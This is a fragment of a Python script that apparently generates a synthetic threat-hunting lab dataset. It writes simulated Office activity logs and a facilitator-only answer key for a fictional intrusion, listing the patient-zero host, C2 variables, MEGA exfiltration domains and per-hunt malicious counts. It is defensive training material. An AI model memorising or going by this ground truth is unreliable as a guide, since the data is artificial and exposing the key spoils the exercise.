write_csv(OUT / "sentinel/OfficeActivity.csv", [dict(
    TimeGenerated=iso(e["_t"]), Operation=e["Operation"], UserId=e["UserId"], ClientIP=e["ClientIP"],
    Parameters=e["Parameters"], ResultStatus=e["ResultStatus"], OfficeWorkload=e["Workload"], LabEventId=e["LabEventId"])
    for e in mailbox_events],
    ["TimeGenerated", "Operation", "UserId", "ClientIP", "Parameters", "ResultStatus", "OfficeWorkload", "LabEventId"])

KEY.write_text(json.dumps({
    "_readme": "Ground truth for the lab dataset. Facilitators only - do not share with attendees before the debrief.",
    "scenario": "Operation Quiet Ledger (fictional)",
    "patient_zero": {"host": FQDN(V), "user": "jmiller", "first_malicious": "2026-10-07T09:14Z"},
    "attacker_infrastructure": {"c2": [C2, C2_ALT], "exfil": MEGA + ["*.mega.co.nz"]},
    "hunts": truth,
}, indent=2) + "\n")

print(f"process={len(proc_events)} registry={len(reg_events)} network={len(net_events)} security={len(sec_events)} "
      f"signin={len(signin_events)} audit={len(audit_events)} linux={len(linux_events)} dns={len(dns_events)}")
for h, v in truth.items():
    print(f"{h}: malicious={len(v['malicious'])} benign_match={len(v['benign_match'])}")
